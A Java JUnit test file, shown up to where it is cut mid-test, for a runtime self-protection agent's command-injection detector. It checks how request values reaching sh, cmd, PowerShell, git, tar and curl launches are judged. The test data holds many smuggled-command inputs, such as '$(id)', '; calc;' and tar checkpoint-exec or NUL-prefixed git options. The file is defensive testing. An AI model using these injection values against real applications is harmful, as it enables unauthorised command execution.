package io.ohmyrasp.agent.core;

import static io.ohmyrasp.agent.core.Seen.loadLibrary;
import static io.ohmyrasp.agent.core.Seen.start;
import static io.ohmyrasp.agent.core.Seen.startScript;
import static io.ohmyrasp.agent.core.Seen.startWith;
import static io.ohmyrasp.agent.core.Seen.write;
import static org.junit.jupiter.api.Assertions.assertEquals;
import static org.junit.jupiter.api.Assertions.assertFalse;
import static org.junit.jupiter.api.Assertions.assertNotEquals;
import static org.junit.jupiter.api.Assertions.assertNull;

import java.util.List;
import org.junit.jupiter.api.Test;

/** What people send to a program that starts others. */
class StartTest {

  /** The program meant a word for its own command, and took two. A person who may hand in a script did not do it here. */
  @Test
  void whoeverBringsTheOptionBringsNoScript() {
    start("cmd", "/C", "id").sends("form name", "/C id").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("bash", "-c", "id").sends("form name", "-c id").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    start("bash", "-c", "id").sends("form script", "id").byUser().isRecorded(Choice.RUN_SCRIPT);
  }

  /** The command goes on in the request, before its name or behind it. A word that stands there alone is in many requests. */
  @Test
  void whoeverNamesTheProgramBringsItsArguments() {
    for (String sent : new String[] {"cat report.txt", "report.txt cat", "x=$(cat report.txt)"}) start("cat", "report.txt").sends("body", sent).isBlocked(Choice.START_PROGRAM);
    start("cat", "report.txt").sends("body", "my cat").byUser().isAllowed();
  }

  /** The program asks its machine for the letter of the disk. That does not say which file it is. */
  @Test
  void theLetterOfADiskIsNoProgram() {
    start("C:\\Windows\\System32\\cmd.exe", "/c", "dir").serving().writes("\\Windows\\System32\\cmd.exe", "/c", "dir").isAllowed();
  }

  /** The name of the program may be a piece of another word. Then nobody has said it. */
  @Test
  void aPieceOfALongerNameIsNotTheName() {
    start("curl").sends("query field", "url").isRecorded(Choice.START_PROGRAM);
    for (String sent : new String[] {"id.txt", "file-id", "/id", "a/id"}) start("id").sends("query file", sent).isRecorded(Choice.START_PROGRAM);
    for (String sent : new String[] {"id", "x id", "(id)"}) start("id").sends("query file", sent).isBlocked(Choice.START_PROGRAM);
  }

  /** A shell takes away the backslash before a sign and the quotes around a name, and then the sign is a letter like any other. */
  @Test
  void whatIsQuotedForTheShellIsAValue() {
    for (String value : new String[] {"kim", "my\\;files", "\\*.txt", "'my file'", "\"my file\""}) {
      start("sh", "-c", "ls " + value).sends("query name", value).writes("sh", "-c", "ls ").isAllowed();
    }
    for (String quote : new String[] {"\"", "'"}) {
      String before = "echo " + quote + "hello ";
      String after = quote + " > a.txt";
      start("sh", "-c", before + "kim; other" + after).sends("query name", "kim; other").writes("sh", "-c", before, after).isAllowed();
      String leaving = "a" + quote + " b " + quote + "c";
      start("sh", "-c", before + leaving + after).sends("query name", leaving).writes("sh", "-c", before, after).isBlocked(Choice.COMMAND_GRAMMAR);
    }
    start("sh", "-c", "echo \"kim$(date)\"").sends("query name", "kim").writes("sh", "-c", "echo \"", "$(date)\"").isAllowed();
    for (String value : new String[] {"${HOME}", "`id`", "$(id)"}) {
      start("sh", "-c", "echo \"hello " + value + "\"").sends("query name", value).writes("sh", "-c", "echo \"hello ").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // A program may write a backslash in front of such a sign, but then in front of each backslash as well.
    for (String[] each : new String[][] {{"$(id)", "\\$(id)"}, {"a `id`", "a \\`id\\`"}, {"\\$(id)", "\\\\\\$(id)"}, {"\\$(id)", "\\$(id)"}}) {
      start("sh", "-c", "echo \"it says " + each[1] + " now\"").sends("query name", "says " + each[0] + " now").writes("sh", "-c", "echo \"it ").isAllowed();
    }
    start("sh", "-c", "echo \"it says \\\\$(id) now\"").sends("query name", "says \\$(id) now").writes("sh", "-c", "echo \"it ").isBlocked(Choice.COMMAND_GRAMMAR);
    // Between single quotes a backslash is a letter, and the quote behind it ends the text.
    start("sh", "-c", "echo 'a\\'; id #'").sends("query name", "a\\'; id #").writes("sh", "-c", "echo '").isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "echo \"a\\\"; id #\" > a.txt").sends("query name", "a\\\"; id #").writes("sh", "-c", "echo \"", "\" > a.txt").isAllowed();
    // The shell says that a quote is missing.
    start("sh", "-c", "echo \"5$").sends("query price", "5$").writes("sh", "-c", "echo \"").isAllowed();
  }

  /** The shell takes them away before it hands over the words. */
  @Test
  void theQuotesOfAProgramKeepNothingFromBeingAnOption() {
    for (String quote : List.of("'", "\"")) {
      start("sh", "-c", "curl " + quote + "-o/tmp/x" + quote).sends("query url", "-o/tmp/x").writes("sh", "-c", "curl " + quote, quote).isBlocked(Choice.COMMAND_GRAMMAR);
      start("sh", "-c", "curl " + quote + "a.txt -o" + quote).sends("query url", "a.txt -o").writes("sh", "-c", "curl " + quote, quote).isAllowed();
      start("sh", "-c", quote + "/tmp/kim" + quote + " -x").sends("query name", "/tmp/kim").writes("sh", "-c", quote, quote + " -x").isBlocked(Choice.START_PROGRAM);
    }
  }

  /** The program puts a version in the middle of the path to its tool. */
  @Test
  void whoeverLeadsOutOfTheDirectoryChoosesTheProgram() {
    String path = "/srv/tools/../../tmp/up/run";
    start(path + ".sh", "-x").writes("/srv/tools/", "/run.sh", "-x").sends("query version", "../../tmp/up").isBlocked(Choice.START_PROGRAM);
    start("sh", "-c", path + ".sh -x").writes("sh", "-c", "/srv/tools/", "/run.sh -x").sends("query version", "../../tmp/up").isBlocked(Choice.START_PROGRAM);
    loadLibrary(path + ".so").writes("/srv/tools/", "/run.so").sends("query version", "../../tmp/up").isBlocked(Choice.LOAD_CODE);
    start("/srv/tools/7.1/run.sh", "-x").writes("/srv/tools/", "/run.sh", "-x").sends("query version", "7.1").isAllowed();
  }

  /** With a hash sign the client takes away what the program wrote behind it. */
  @Test
  void whoeverBeginsACommentLeavesOutTheRest() {
    start("sh", "-c", "tar cf a.tar kim # --exclude=keys").sends("query name", "kim #").writes("sh", "-c", "tar cf a.tar ", " --exclude=keys").isBlocked(Choice.COMMAND_GRAMMAR);
    // Only at the beginning of a word is it one.
    for (String shell : List.of("sh -c", "powershell -Command")) {
      for (String sent : List.of("C#", "issue#12", "http://kim.example/a#b")) start(shell.split(" ")[0], shell.split(" ")[1], "grep " + sent + " a.txt").sends("query name", sent).writes(shell.split(" ")[0], shell.split(" ")[1], "grep ", " a.txt").isAllowed();
    }
    start("sh", "-c", "ls 'a'#1; id").sends("query name", "1; id").writes("sh", "-c", "ls 'a'#").isBlocked(Choice.COMMAND_GRAMMAR);
    // What the program says there starts nothing.
    start("sh", "-c", "# made from /srv/in/kim.sh\ndate").sends("query file", "/srv/in/kim.sh").writes("sh", "-c", "# made from ", "\ndate").isAllowed();
  }

  /** Whoever pastes a piece of a program has the signs of a shell in it, and Maven puts such a command together in a class that is no longer running. */
  @Test
  void signsWithoutAWordSayNothing() {
    for (String text : List.of("if (a && b) return x;", "\"'\\\"`\", a", "use '\\t' for that", "say \"true\" (or not)")) {
      start("sh", "-c", "cd '/tmp/shop' && 'java' -version; true").sends("form text", text).writes("sh", "-c").isAllowed();
      startWith("LD_LIBRARY_PATH=/tmp/lib", "java").sends("form text", text + " in /tmp").writes("java").isRecorded(Choice.COMMAND_GRAMMAR);
      start("/opt/tools/git", "pull").sends("form text", text + " in /opt/tools and elsewhere").writes("git", "pull").isRecorded(Choice.START_PROGRAM);
    }
    // A program that splits a list of hosts asks each of them.
    for (String host : List.of("$(id)", "`id`", ";id", "a|id", "a&id")) {
      start("sh", "-c", "ping -c 1 " + host).sends("query hosts", "10.0.0.1," + host).writes("sh", "-c", "ping -c 1 ").isBlocked(Choice.COMMAND_GRAMMAR);
    }
  }

  /** A sign that a shell reads as itself is a letter like any other. */
  @Test
  void aPriceMayHaveACurrency() {
    for (String price : new String[] {"US$", "5$", "a$,b", "C$/kg"}) start("sh", "-c", "printf %s " + price + " | tee a.txt").sends("query unit", price).writes("sh", "-c", "printf %s ", " | tee a.txt").isAllowed();
    for (String more : new String[] {"$HOME", "$(id)", "a$b", "$1", "${a}", "$'a'", "$$"}) start("sh", "-c", "printf %s " + more + " | tee a.txt").sends("query unit", more).writes("sh", "-c", "printf %s ", " | tee a.txt").isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "printf %s US$HOME").sends("query unit", "US$").writes("sh", "-c", "printf %s ", "HOME").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  @Test
  void aNameBehindADollarIsNoProgram() {
    start("sh", "-c", "echo $HOME").sends("query name", "HOME").writes("sh", "-c", "echo $").isAllowed();
    start("cmd", "/c", "echo %HOME% > a.txt").sends("query name", "HOME").writes("cmd", "/c", "echo %", "% > a.txt").isAllowed();
  }

  /** PowerShell takes the curved quotes of a text processor for straight ones, and any of a kind ends a text that another one began. */
  @Test
  void aCurvedQuoteEndsATextInPowerShell() {
    for (String kind : List.of("'\u2018\u2019\u201a\u201b", "\"\u201c\u201d\u201e")) {
      String straight = kind.substring(0, 1);
      String other = straight.equals("'") ? "\"" : "'";
      for (String sign : kind.split("")) {
        String name = "a" + sign + "; calc; " + sign + "b";
        for (String quote : List.of(straight, sign)) {
          Seen seen = start("powershell", "-Command", "Get-Item " + quote + "C:\\up\\" + name + quote).sends("query name", name).writes("powershell", "-Command", "Get-Item " + quote + "C:\\up\\", quote);
          seen.byStranger().isBlocked(Choice.COMMAND_GRAMMAR);
          seen.byUser().isBlocked(Choice.COMMAND_GRAMMAR);
          // Twice it stands for itself.
          start("powershell", "-Command", "Get-Item " + quote + "C:\\up\\" + name.replace(sign, sign + sign) + quote).sends("query name", name).writes("powershell", "-Command", "Get-Item " + quote + "C:\\up\\", quote).isAllowed();
        }
        start("powershell", "-Command", "Get-Item " + other + "C:\\up\\" + name + other).sends("query name", name).writes("powershell", "-Command", "Get-Item " + other + "C:\\up\\", other).isAllowed();
      }
    }
    start("powershell", "-Command", "Write-Host \u201cHello $(calc)\u201d").sends("query name", "$(calc)").writes("powershell", "-Command", "Write-Host \u201cHello ", "\u201d").isBlocked(Choice.COMMAND_GRAMMAR);
    // Somebody typed all of it, and the program shows where he was.
    start("powershell", "-Command", "cd C:\\srv; Write-Host \u201chello\u201d; date").sends("form script", "Write-Host \u201chello\u201d; date").writes("powershell", "-Command", "cd C:\\srv; ").byUser().isRecorded(Choice.RUN_SCRIPT);
  }

  @Test
  void whateverLooksLikeADashIsOneForPowerShell() {
    for (String dash : List.of("-", "\u2013", "\u2014", "\u2015")) {
      start("powershell", "-Command", "curl " + dash + "o/tmp/x").sends("query name", dash + "o/tmp/x").writes("powershell", "-Command", "curl ").isBlocked(Choice.COMMAND_GRAMMAR);
      start("docker", "exec", "web", "powershell", dash + "Command", "show(1)").sends("query name", "show(1)").writes("docker", "exec", "web", "powershell", dash + "Command").isBlocked(Choice.RUN_SCRIPT);
      start("powershell", "-Command", "calc " + dash + "x").sends("query name", "calc " + dash + "x").writes("powershell", "-Command").isBlocked(Choice.RUN_SCRIPT);
    }
    start("sh", "-c", "curl \u2013o/tmp/x").sends("query name", "\u2013o/tmp/x").writes("sh", "-c", "curl ").isAllowed();
  }

  /** What stands on no key means nothing to these shells. */
  @Test
  void aSignOfAnotherLanguageIsALetterForAShell() {
    for (String shell : List.of("sh -c", "cmd /c")) {
      String[] argv = shell.split(" ");
      for (String name : List.of("O\u2019Brien", "5 \u20ac \u2013 \u201cnew\u201d\u2026", "\u00abkim\u00bb", "\u4e2d\u6587\uff0c\u3002")) {
        start(argv[0], argv[1], "echo " + name).sends("query name", name).writes(argv[0], argv[1], "echo ").isAllowed();
        start(argv[0], argv[1], "echo " + name + " & calc").sends("query name", name + " & calc").writes(argv[0], argv[1], "echo ").isBlocked(Choice.COMMAND_GRAMMAR);
      }
    }
    // Windows takes a blank that no line may be cut at for a blank.
    start("sh", "-c", "ls a\u00a0b").sends("query name", "a\u00a0b").writes("sh", "-c", "ls ").isAllowed();
    start("cmd", "/c", "dir a\u00a0/s").sends("query name", "a\u00a0/s").writes("cmd", "/c", "dir ").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** Each shell has a sign that makes the next one a letter. A program puts it there for the client, and he may not end his text with one. */
  @Test
  void aSignThatEscapesTakesAwayWhatTheNextOneMeans() {
    for (String shell : List.of("sh -c \\", "cmd /c ^", "powershell -Command `")) {
      String[] argv = shell.split(" ");
      String sign = argv[2];
      for (String[] each : new String[][] {{"research&development", "research" + sign + "&development"}, {"kim" + sign, "kim" + sign + sign}, {"kim" + sign + sign, "kim" + sign + sign}, {"2" + sign + "10", "2" + sign + "10"}}) {
        start(argv[0], argv[1], "echo " + each[1] + "&date").sends("query name", each[0]).writes(argv[0], argv[1], "echo ", "&date").isAllowed();
      }
      for (String sent : List.of("kim" + sign, "kim" + sign + sign + sign)) {
        start(argv[0], argv[1], "echo " + sent + "&date").sends("query name", sent).writes(argv[0], argv[1], "echo ", "&date").isBlocked(Choice.COMMAND_GRAMMAR);
      }
      start(argv[0], argv[1], "curl " + sign + "-o/tmp/x").sends("query name", sign + "-o/tmp/x").writes(argv[0], argv[1], "curl ").isBlocked(Choice.COMMAND_GRAMMAR);
      // Between double quotes Windows takes it for a letter, and other shells do so between single ones.
      Seen seen = start(argv[0], argv[1], "echo \"kim" + sign + "\" && date").sends("query name", "kim" + sign).writes(argv[0], argv[1], "echo \"", "\" && date");
      if (sign.equals("^")) seen.isAllowed();
      else seen.isBlocked(Choice.COMMAND_GRAMMAR);
      if (!sign.equals("^")) start(argv[0], argv[1], "echo 'kim" + sign + "' && date").sends("query name", "kim" + sign).writes(argv[0], argv[1], "echo '", "' && date").isAllowed();
    }
    start("sh", "-c", "curl '\\-o'/tmp/x").sends("query name", "'\\-o'/tmp/x").writes("sh", "-c", "curl ").isAllowed();
  }

  /** Windows knows a backslash in a path, and nothing else is quoted by it. */
  @Test
  void theShellsOfWindowsReadACommandInTheirOwnWay() {
    start("cmd", "/c", "dir C:\\my files").sends("query name", "C:\\my files").writes("cmd", "/c", "dir ").isAllowed();
    start("cmd", "/c", "dir C:\\& whoami").sends("query name", "C:\\& whoami").writes("cmd", "/c", "dir ").isBlocked(Choice.COMMAND_GRAMMAR);
    start("cmd.exe", "/d", "/s", "/c", "whoami /all > a.txt").sends("form tool", "whoami /all").writes("/d", "/s", "/c", " > a.txt").isBlocked(Choice.RUN_SCRIPT);
    start("powershell", "-Command", "dir 'my files; old' -Name").sends("query name", "my files; old").writes("powershell", "-Command", "dir '", "' -Name").isAllowed();
    start("powershell", "-Command", "dir kim; whoami").sends("query name", "kim; whoami").writes("powershell", "-Command", "dir ").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  @Test
  void anOptionThatRunsCodeDoesSoInAShellToo() {
    String option = "--checkpoint-action=exec=id";
    for (String sent : new String[] {option, " " + option}) {
      start("sh", "-c", "tar cf a.tar" + (sent.equals(option) ? " " : "") + sent).sends("query name", sent).writes("sh", "-c", "tar cf a.tar").isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // The program has the option, and the client the name of the file.
    start("sh", "-c", "git diff --output=kim.txt").sends("query name", "kim.txt").writes("sh", "-c", "git diff --output=").isAllowed();
    start("bash", "-c", "-e", "ping 8.8.8.8; id").sends("query host", "8.8.8.8; id").writes("bash", "-c", "-e", "ping ").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** The command with which a build server runs the script in a directory of {@code place} that has a new name each time. */
  private static List<String> step(String place, String name) {
    String directory = place + "/durable-" + name;
    return List.of("nohup", "sh", "-c", "cp '" + directory + "/script.sh' '" + directory + "/script.sh.copy'; { while [ -d '" + directory + "' ]; do sleep 3; done } & "
        + "jsc=durable-" + name + name + "; COOKIE=$jsc sh -xe  '" + directory + "/script.sh.copy' > '" + directory + "/log.txt' 2>&1; wait");
  }

  /** The program took his word for a value, and he wrote the option that makes a script of it. That is none that he was asked for. */
  @Test
  void whoeverWritesTheOptionAsWellHandsInNoScript() {
    for (String between : List.of(" ", "'", "\"", ",", "[", "\", \"", " [\"")) {
      for (String[] argv : new String[][] {{"sh", "-c", "id -a; date"}, {"docker", "run", "x", "sh", "-c", "id -a; date"}}) start(argv).sends("query name", "x -c" + between + "id -a; date").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    }
    start("sh", "-c", "id -a; date").sends("query name", "x -c=id -a; date").byUser().isRecorded(Choice.RUN_SCRIPT);
  }

  /** One word is in most programs, but not with a sign in front that a shell takes for the end of a command. */
  @Test
  void aShortCommandBehindASignOfTheShellIsHis() {
    for (String sign : List.of("|", ";", "&", "`", "$(", "<", ">", "||", "&&", "| ", "|\"")) {
      start("sh", "-c", "ls " + sign + "id").sends("query names", "a, " + sign + "id, b").byStranger().isBlocked(Choice.COMMAND_GRAMMAR);
    }
    for (String sign : List.of("\n", "\n\n")) start("sh", "-c", "ls cup" + sign + "shutdown").sends("query name", "tea" + sign + "shutdown").byStranger().isBlocked(Choice.COMMAND_GRAMMAR);
    start("sh", "-c", "ls id").sends("query names", "a, id, b").byStranger().isRecorded(Choice.START_PROGRAM);
  }

  /** The same script is started again and again, under new names. */
  @Test
  void namesThatAProgramMakesUpAreNotPartOfWhatItDoes() {
    Object known = new Start(step("/tmp/shop", "7046f9e1"), List.of(), "make").shape();
    assertEquals(known, new Start(step("/tmp/shop", "b32d17fa"), List.of(), "make").shape());
    assertEquals(known, new Start(step("/tmp/shop", "B32D17FA"), List.of(), "make").shape());
    assertNotEquals(known, new Start(step("/tmp/shop", "b32d17fa"), List.of(), "make all").shape());
    assertNotEquals(known, new Start(step("/tmp/farm", "b32d17fa"), List.of(), "make").shape());
    Object other = new Start(List.of("sh", "/tmp/a.sh", "3f1c2b9a-77aa-4e01-9c1d-00112233aabb"), List.of(), "make").shape();
    assertEquals(other, new Start(List.of("sh", "/tmp/b.sh", "90ab12cd-1234-4abc-8def-aabbccddeeff"), List.of(), "make").shape());
    assertEquals(other, new Start(List.of("sh", "/tmp/b.sh", "90AB12CD-1234-4ABC-8DEF-AABBCCDDEEFF"), List.of(), "make").shape());
    assertNotEquals(other, new Start(List.of("sh", "/tmp/b.sh", "facade"), List.of(), "make").shape());
  }

  /** Two commands begin alike when they come from the same place, and each names a file of its own. */
  @Test
  void whoeverNamesAnotherFileDidNotWriteTheOption() {
    String agent = "-javaagent:/srv/a.jar";
    start("java", agent).sends("query options", agent).writes("java").isBlocked(Choice.COMMAND_GRAMMAR);
    start("java", agent).sends("message", "-javaagent:/srv/b.jar").writes("java").holds("/srv/a.jar").isAllowed();
    start("sh", "-c", "java " + agent).sends("message", "-javaagent:/srv/b.jar").writes("sh", "-c", "java ", "/srv/a.jar").isAllowed();
  }

  /** It prints something or waits for more. */
  @Test
  void aCommandMayEndWithAnOption() {
    for (String[] argv : new String[][] {{"bash", "-c"}, {"bash", "-c", "-x"}, {"cmd", "/c"}, {"python3", "-c"}, {"env", "-i"}, {"env", "A=1"}, {"sh"}}) start(argv).isAllowed();
    assertEquals(List.of(), Start.scriptsOf(List.of("sh")));
    assertEquals(List.of(), Start.scriptsOf(List.of("bash", "--version")));
  }

  @Test
  void theFileOfAScriptIsKnownFromTheCommand() {
    for (String option : new String[] {"-x", "--norc"}) assertEquals(List.of("/srv/run.sh"), Start.scriptsOf(List.of("bash", option, "/srv/run.sh", "a")));
    assertEquals(List.of("\\tools\\run.bat"), Start.scriptsOf(List.of("\\tools\\run.bat")));
  }

  @Test
  void aValueInAProgramOfAnInterpreterStaysAValue() {
    start("python3", "-c", "show('kim'); run('id')").sends("query name", "kim'); run('id").writes("python3", "-c", "show('", "')").isBlocked(Choice.COMMAND_GRAMMAR);
    // Where Java does not start the program itself, an argument ends at a zero.
    start("git", "archive", "--prefix=x\0--exec=id").sends("query prefix", "\0--exec=id").writes("git", "archive", "--prefix=x").isBlocked(Choice.COMMAND_GRAMMAR);
    start("git", "log", "\0--output=/tmp/x").sends("query name", "\0--output=/tmp/x").writes("git", "log").isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** The files of a script that a program writes hold lines of its own. */
  @Test
  void aScriptInAFileIsJudgedByItsLines() {
    startScript("cd /srv\nsize=20\nexit 0", "bash", "/tmp/run").sends("query filter", "page=1;size=20;name").writes("bash").isAllowed();
    startScript("cd /srv\ndate\nexit 0", "bash", "/tmp/run").sends("query script", "date").isBlocked(Choice.RUN_SCRIPT);
    // So much was sent that not all of it was kept. The program shares a word with this script, and that explains nothing.
    startScript("echo one", "bash", "/tmp/run").sends("query id", "7").isCut().writes("bash", "/tmp/run", "echo").isBlocked(Choice.RUN_SCRIPT);
  }

  private static final String SAVED = """
      # It's the count of {{ outputs.count }}
      for i in 1 2 3; do
        echo "pot $i of {{ outputs.count }}, for {{ outputs.shop }}"
      done
      ls -la | head -3 && echo 'done; 50% off'""";
  private static final String FILLED = SAVED.replace("{{ outputs.count }}", "4").replace("{{ outputs.shop }}", "Kim's");
  private static final String IN_YAML = "tasks:\n  - id: tea\n    script: |\n" + SAVED.indent(6) + "    image: tea\n";

  /** Programs that run what people write put something in front of it, join several fields of a form, or fill in what a sign stands for. */
  @Test
  void whoeverWritesACommandFromItsBeginningHandsInAScript() {
    String script = "echo \"tea for $SHOP\" > tea.txt\ndate +%Y\necho done";
    for (String before : List.of("set -e\n", "#!/bin/sh\nexport A=1\n", "cd /srv/work && ", "cd /srv/work; ", "nohup ", "sudo -u app ")) {
      for (String behind : List.of("", "\n", " > /tmp/out.txt 2>&1", " 2>/dev/null", " &")) {
        for (String own : List.of(script, "echo \"one of $ONE\"", "mvn -q package", "./build.sh")) handsIn(before + own + behind, own);
      }
    }
    start("sh", "-c", "date +%Y\necho done").sends("form first", "date +%Y").sends("form second", "echo done").byUser().isRecorded(Choice.RUN_SCRIPT);
    for (String before : List.of("", "set -e\n", "cd /srv/work\n")) {
      handsIn(before + FILLED, SAVED);
      handsIn(before + FILLED, IN_YAML);
    }
    handsIn("set -e\ndocker run \\\n  -v /srv/tea:/tea \\\n  tea:4 brew --cup\n", "script: |\n    docker run \\\n      -v /srv/tea:/tea \\\n      tea:{{ v }} brew --cup\n");
    // A sign that begins a line, two side by side, a long one, a comment that says the same, and a long command.
    handsIn("set -e\ndocker run --rm \\\ntea:4 brew --cup && date\n", "script: |\n    docker run --rm \\\n    {{ image }} brew --cup && date\n");
    handsIn("set -e\ntar czf tea2026.tgz leaves && date\n", "script: tar czf ${ name }${ year }.tgz leaves && date\n");
    handsIn("set -e\ntea 4 brew && date\n", "script: tea {{ inputs.how_many_cups_of_tea_somebody_wants_today || 'three' }} brew && date\n");
    handsIn("set -e\ntea 4 brew && date\n", "# brew && date\nscript: tea {{ v }} brew && date\n");
    String options = "--with /srv/tea/leaves ".repeat(60);
    handsIn("set -e\ntea " + options + "4 brew && date\n", "script: tea " + options + "{{ v }} brew && date\n");
    // The name of the program is what another command says.
    handsIn("export A=1; $(which tea) --cups 4 --hot; date", "export A=1; $(which tea) --cups {{ v }} --hot; date");
  }

  /** Each product has its own sign for a place that it shall fill in. With a sign behind the braces it leaves something out instead. */
  @Test
  void aCommandOfOneLineMayHavePlacesForTheProgram() {
    for (String place : List.of("{{ v }}", "{{v}}", "${v}", "#{v}", "%{v}", "@{v}", "$[v]", "@v@", "@shop.v:1-2@", "${v}{{ w }}", "{{ inputs.how_many_cups_of_tea_somebody_wants_today || 'three' }}")) {
      for (String before : List.of("", "nohup ", "cd /srv && ")) {
        start("sh", "-c", before + "tea --cups 4 --hot && date").sends("body", "run: tea --cups " + place + " --hot && date").byUser().isRecorded(Choice.RUN_SCRIPT);
      }
    }
    for (String place : List.of("{{#if v}}", "{{/if}}", "{{^v}}", "{{! v }}", "{{> v}}", "{v}", "$v", "[v]", "@v", "{{ v\n}}", "${ v\n}", "$[ v\n]")) {
      start("sh", "-c", "tea --cups 4 --hot && date").sends("body", "run: tea --cups " + place + " --hot && date").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // What he wrote between two places has to be there.
    for (String place : List.of("{{ v }}", "${v}", "$[v]")) {
      start("sh", "-c", "tea 1 --hot 2 --fast && date").sends("body", "run: tea " + place + " --cold " + place + " --fast && date").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // What stands behind the last place may stand behind another one as well, and the command may be long.
    String options = "--with /srv/tea/leaves ".repeat(60);
    for (String[] each : new String[][] {{"tar czf a.tgz x; date && tea b.tgz x; date", "run: tar czf ${a}.tgz x; date && tea ${b}.tgz x; date"}, {"nohup tea " + options + "4 brew && date", "run: tea " + options + "{{ v }} brew && date"}}) {
      start("sh", "-c", each[0]).sends("body", each[1]).byUser().isRecorded(Choice.RUN_SCRIPT);
    }
  }

  /** He also says where the script shall run, and the program writes that into a line of its own. */
  @Test
  void whoeverHandsInAScriptFillsInValuesAsWell() {
    String own = "mvn -q package\necho \"built for $SHOP\"";
    String json = "{\"dir\": \"/srv/work/job7\", \"env\": \"SHOP=kim and ann\", \"script\": \"" + own.replace("\"", "\\\"").replace("\n", "\\n") + "\", \"log\": \"/srv/log/job7.txt\"}";
    for (String script : List.of("#!/bin/bash\ncd /srv/work/job7\n" + own + "\n", "#!/bin/bash\nexport 'SHOP=kim and ann'\ncd /srv/work/job7\n" + own + "\necho done > /srv/log/job7.txt\n")) {
      startScript(script, "bash", "/tmp/job9.sh").sends("body", json).byUser().isRecorded(Choice.RUN_SCRIPT);
      start("bash", "-c", script).sends("body", json).byUser().isRecorded(Choice.RUN_SCRIPT);
    }
    // In a format that nobody knows the values do not stand alone. The one in the first line breaks out of it.
    startScript("ping -c 1 8.8.8.8; curl 192.0.2.7/a\ntraceroute -m 9 example.org", "bash", "/tmp/job9.sh").sends("message", "\u0001x8.8.8.8; curl 192.0.2.7/a\u0002y -m 9 example.org\u0001z").byUser()
        .isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** For an apostrophe a program ends its quotes and begins them again behind it. Then the shell reads what was sent. */
  @Test
  void whoeverWritesAnApostropheIntoAValueWritesNoCommand() {
    for (String sent : List.of("O'Brien; a < b $(x)", "Fry's tea; a < b", "a; b'c", "tea 'n' toast & jam", "'; id; '")) {
      for (String apostrophe : List.of("'\"'\"'", "'\\''")) {
        String quoted = "echo tea for '" + sent.replace("'", apostrophe) + "' >> /srv/orders";
        for (Seen seen : List.of(start("sh", "-c", quoted), startScript(quoted + "\ndate", "sh", "/tmp/order1.sh"))) seen.sends("json who", sent).writes("sh", "-c", "/tmp/order1.sh", "echo tea for '", "' >> /srv/orders").isAllowed();
      }
    }
    // We may not know who wrote the quotes.
    start("sh", "-c", "brew tea for 'our friend kim' now").sends("query name", "kim").writes("sh", "-c", "brew tea for ", " now").isAllowed();
    // Nobody quotes it here, and what the program writes behind it is read in another way.
    for (String sent : List.of("O'Brien; a < b", "a'; id; 'b", "a'\"'\"'; id; '")) {
      start("sh", "-c", "echo tea for '" + sent + "' && rm -f '/srv/a'").sends("json who", sent).writes("sh", "-c", "echo tea for '", "' && rm -f '/srv/a'").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
    }
    // Between the other quotes the shell still runs what is in there.
    start("sh", "-c", "echo \"a\"\"$(id)\"").sends("json who", "\"$(id)").writes("sh", "-c", "echo \"a\"").byUser().isBlocked(Choice.COMMAND_GRAMMAR);
  }

  /** Somebody handed in a script, and minutes later the program writes one that begins like it. */
  @Test
  void whoeverWroteTheBeginningOfAScriptMayNotAnswerForAnother() {
    for (String header : List.of("#!/bin/bash\n", "#!/usr/bin/env bash\n")) {
      write("/tmp/3-4.sh", header + "echo one; ls").sends("form script", header + "echo two; ls").isAllowed();
      write("/tmp/3-4.sh", header + "echo \"hello from the shop, one\"\n").sends("form script", header + "echo \"hello from the shop, $1 & $2\"").byUser().isAllowed();
      write("/tmp/3-4.sh", header + "echo \"hello from the shop, one\"\nls /srv\n").sends("form script", header + "echo \"hello from the shop, $1 & $2\"").byUser().isRecorded(Choice.WRITE_CODE);
    }
    // It is his script in which the program filled something in.
    write("/tmp/3-4.sh", "echo 9 pots\nls -la | sort\n").sends("form script", "echo @option.size@ pots\nls -la | sort").byUser().isAllowed();
    write("/tmp/3-4.sh", "cd /srv\necho 9 pots\nls -la | sort\n").sends("form script", "echo @option.size@ pots\nls -la | sort").byUser().isRecorded(Choice.WRITE_CODE);
    write("/tmp/3-4.sh", "echo 9 pots\nls -la | sort\n").sends("form size", " pots\nls -la | sort").byUser().isBlocked(Choice.WRITE_CODE);
  }

  /** The first line of a script says who shall read it, and others start the same shell. */
  @Test
  void whoeverSaysWhoShallReadHisScriptStartsNoProgram() {
    for (String shell : List.of("/bin/sh", "/usr/bin/env", "bash")) {
      for (String text : List.of("#!/bin/sh\necho hello", "#!/usr/bin/env bash\necho hello", "It is about /bin/sh and its options")) {
        start(shell, "-c", "rm -f /tmp/11-32.sh").sends("json script", text).byUser().isNotBlamedOn(text);
      }
    }
    for (String line : List.of("#!/usr/bin/env bash", "#! /usr/bin/env -S bash", "#!/opt/tools-1.2/my_bin/env bash")) {
      start("bash").isNotBlamedOn(line + "\necho hello");
      startScript(line + "\nset -e\nmake all\n", "bash", "/tmp/a.sh").isNotBlamedOn(line + "\necho hello");
    }
    start("/bin/sh", "/srv/a.sh").sends("json script", "#!/bin/sh\necho hello").sends("json shell", "/bin/sh").byUser().isBlocked(Choice.START_PROGRAM);
    start("/srv/up/tool", "-x").sends("json script", "run #!/bin/sh and\n/srv/up/tool").byUser().isBlocked(Choice.START_PROGRAM);
  }

  /**
   * A server that runs programs says in its addresses which of its own is meant, and a repository tells what somebody changed. These
   * files lie where the program keeps them.
   */
  @Test
  void whoeverNamesAFileOfTheProgramDoesNotChooseWhatRuns() {
    String push = "{\"message\": \"Fix the port\", \"modified\": [\"restart.sh\", \"scripts/build.sh\", \"./deploy.sh\", \"gradlew.bat\", \"tools\\\\build-all.bat\"]}";
    for (String[] argv : new String[][] {
